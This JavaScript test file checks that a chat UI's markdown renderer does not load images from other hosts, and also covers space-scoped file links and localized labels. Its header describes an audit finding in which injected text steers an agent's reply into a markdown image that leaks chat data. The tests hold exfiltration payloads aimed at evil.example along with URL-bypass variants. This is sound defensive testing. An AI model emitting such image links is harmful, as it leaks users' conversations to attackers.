/**
 * Model output never makes the browser load an image from another host
 * (audit 2026-09-30, AUD-018).
 *
 * A reply is steerable by any untrusted text the agent read -- a web page,
 * an email, a document -- and `![](https://attacker/c?d=<chat data>)` used to
 * render as <img>, so the browser sent the data the moment the reply painted.
 * Only this server's own images load now; another host's image is a link the
 * reader chooses to open, and "//host" and "/\host" (which browsers resolve to
 * another host) are not "this server".
 *
 * Run: node tests/js/test_markdown_images.js
 */
"use strict";

const fs = require("fs");
const path = require("path");

global.window = global;

const src = fs.readFileSync(
  path.join(__dirname, "..", "..", "kazma-ui", "kazma_ui", "static", "js", "streaming.js"),
  "utf8",
);
const start = src.indexOf("var mdRender = (function()");
const end = src.indexOf("function copyCode", start);
if (start < 0 || end < 0) {
  console.error("Could not locate mdRender in streaming.js");
  process.exit(1);
}
const expr = src.slice(start, end).trim().replace(/^var mdRender = /, "").replace(/;?\s*$/, "");
// eslint-disable-next-line no-eval
const mdRender = eval("(" + expr + ")");

let fail = 0;
function assert(name, cond, detail) {
  if (!cond) {
    console.error("FAIL", name, (detail || "").slice(0, 300));
    fail += 1;
  } else {
    console.log("OK", name);
  }
}

const BS = "\\";
const offSite = [
  ["https image", "![chart](https://evil.example/c?d=secret)"],
  ["protocol-relative image", "![x](//evil.example/a.png)"],
  ["backslash image", "![x](/" + BS + "evil.example/a.png)"],
  ["tab image", "![x](/\t/evil.example/a.png)"],
];
for (const [name, md] of offSite) {
  const html = mdRender(md);
  assert(name + ": no <img>", html.indexOf("<img") < 0, html);
  assert(name + ": no src to another host", !/src="(https?:)?\/\/|src="\/\\/i.test(html), html);
}

const link = mdRender("![chart](https://evil.example/c?d=secret)");
assert(
  "an https image becomes a link the reader opens",
  link.indexOf('<a href="https://evil.example/c?d=secret"') >= 0 &&
    link.indexOf('target="_blank"') >= 0 &&
    link.indexOf('rel="noopener noreferrer"') >= 0 &&
    link.indexOf(">chart</a>") >= 0,
  link,
);

const own = mdRender("![logo](/static/img/kazma-icon.png)");
assert("this server's image still loads", own.indexOf('<img src="/static/img/kazma-icon.png"') >= 0, own);

// An off-site image with no alt text is one anchor, not a nested pair (the
// auto-URL linkifier must not re-wrap the visible URL).
const noAlt = mdRender("![](https://www.evil.example/c?d=secret)");
assert("no-alt off-site image is a single anchor", (noAlt.match(/<a /g) || []).length === 1, noAlt);
assert("no-alt off-site image is not nested", !/<a [^>]*>[^<]*<a /.test(noAlt), noAlt);
assert("no-alt off-site image keeps the full URL in href and title",
  noAlt.indexOf('href="https://www.evil.example/c?d=secret"') >= 0 &&
    noAlt.indexOf('title="https://www.evil.example/c?d=secret"') >= 0, noAlt);
assert("no-alt off-site image shows the URL without scheme/www",
  noAlt.indexOf('>evil.example/c?d=secret</a>') >= 0, noAlt);

const relLink = mdRender("[go](//evil.example/x)");
assert("a '//host' link is not a same-site link", relLink.indexOf('href="//evil.example') < 0, relLink);
const siteLink = mdRender("[chat](/chat)");
assert("a same-site link still works", siteLink.indexOf('<a href="/chat">chat</a>') >= 0, siteLink);

// Negative control: the image rule this replaced.
function oldImageRule(md) {
  const esc = (s) => String(s).replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]);
  return esc(md).replace(/!\[([^\]]*)\]\(([^)]+)\)/g, function (_, alt, url) {
    const decodedUrl = url.replace(/&amp;/g, "&");
    if (/^(https?:\/\/|\/)/i.test(decodedUrl)) {
      return '<img src="' + esc(decodedUrl) + '" alt="' + esc(alt) + '" loading="lazy" class="md-img">';
    }
    return esc(alt || "");
  });
}
assert(
  "negative control: the old rule loaded the attacker's image",
  oldImageRule("![chart](https://evil.example/c?d=secret)").indexOf('<img src="https://evil.example/c?d=secret"') >= 0,
);
assert(
  "negative control: the old rule loaded a '//host' image",
  oldImageRule("![x](//evil.example/a.png)").indexOf('<img src="//evil.example/a.png"') >= 0,
);

// ── This server's images and files name the tab's space (2026-12-18) ────
// Live: a person in two spaces asked the web chat for a picture; the reply's
// <img> named no space (an image carries no header), the server refused it
// 400 space_required, and the picture was an empty box. The address names
// the space through the page's one helper, window.kazmaSpaceUrl.
const FILE = "/api/chat/files/att_18fc2298f18b43deacaab7e6edd39c31";
const DOC = "/api/chat/files/att_" + "a".repeat(32);
global.kazmaSpaceUrl = (url) => url + (url.indexOf("?") < 0 ? "?" : "&") + "space=team";

const pic = mdRender("![sunset](" + FILE + ")");
assert("a chat picture's image names the space",
  pic.indexOf('<img src="' + FILE + '?space=team" alt="sunset" loading="lazy" class="md-img">') >= 0, pic);
assert("the picture opens full size in a new tab, at the same named address",
  /<a class="md-img-open" href="\/api\/chat\/files\/att_[0-9a-f]{32}\?space=team" target="_blank" rel="noopener" aria-label="[^"]+"><img /.test(pic), pic);
assert("the picture has a Download button that names the space and asks for an attachment",
  pic.indexOf('class="btn btn-icon btn-sm md-file-download" href="' + FILE + '?download=1&amp;space=team" download') >= 0, pic);
assert("the Download button has a name", /md-file-download"[^>]*aria-label="Download sunset"[^>]*title="Download"/.test(pic), pic);

const card = mdRender("[report.pdf](" + DOC + ")");
assert("a shared document is a card that names its file",
  card.indexOf('data-chat-file="att_' + "a".repeat(32) + '"') >= 0 &&
    card.indexOf('<bdi class="md-file-name" translate="no" dir="auto">report.pdf</bdi>') >= 0, card);
assert("the card says the file's type", card.indexOf('data-chat-file-detail>PDF</span>') >= 0, card);
assert("the card's Download names the space",
  card.indexOf('href="' + DOC + '?download=1&amp;space=team" download') >= 0, card);
const clip = mdRender("[clip.mp4](" + DOC + ")");
assert("a shared video is a card with Download (the route serves it as an attachment)",
  clip.indexOf("<video") < 0 && clip.indexOf("data-chat-file-detail>MP4</span>") >= 0 &&
    clip.indexOf("md-file-download") >= 0, clip);

const siteImage = mdRender("![logo](/static/img/kazma-icon.png)");
assert("another of this server's images opens full size but has no Download",
  siteImage.indexOf("md-img-open") >= 0 && siteImage.indexOf("md-file-download") < 0, siteImage);
const pageLink = mdRender("[go](/api/research/papers/file?path=a.md)");
assert("a same-site link the browser follows names the space",
  pageLink.indexOf('<a href="/api/research/papers/file?path=a.md&amp;space=team">go</a>') >= 0, pageLink);
assert("an off-site image is still a link, never told the space",
  mdRender("![x](https://evil.example/a.png)").indexOf("space=") < 0);

// The words come from the catalog, in the page's language.
global.kazmaT = (key, fallback, vars) => {
  const ar = { "chat.file_download": "تنزيل", "chat.file_download_named": "تنزيل {name}",
    "chat.file_open_full": "فتح الصورة بحجمها الكامل في علامة تبويب جديدة" }[key];
  let text = ar || fallback;
  for (const k in vars || {}) text = text.split("{" + k + "}").join(String(vars[k]));
  return text;
};
const arPic = mdRender("![غروب](" + FILE + ")");
assert("Arabic: the Download button's name", arPic.indexOf('aria-label="تنزيل غروب"') >= 0 && arPic.indexOf('title="تنزيل"') >= 0, arPic);
assert("Arabic: the full-size link's name", arPic.indexOf('aria-label="فتح الصورة بحجمها الكامل في علامة تبويب جديدة"') >= 0, arPic);
delete global.kazmaT;

// Spaces off, or no space script: the address is exactly as before.
delete global.kazmaSpaceUrl;
const plain = mdRender("![sunset](" + FILE + ")");
assert("with no space helper the image's address is unchanged",
  plain.indexOf('<img src="' + FILE + '" alt="sunset"') >= 0 && plain.indexOf("space=") < 0, plain);
assert("with no space helper the Download is the bare attachment address",
  plain.indexOf('href="' + FILE + '?download=1" download') >= 0, plain);

// Negative control: the image rule of the live bug drew the bare address
// whatever the page's space, which a person in two spaces is refused.
global.kazmaSpaceUrl = (url) => url + "?space=team";
assert(
  "negative control: the old rule's image named no space",
  oldImageRule("![sunset](" + FILE + ")").indexOf('<img src="' + FILE + '" ') >= 0,
);
delete global.kazmaSpaceUrl;

if (fail) {
  console.error(fail + " failure(s)");
  process.exit(1);
}
console.log("all passed");
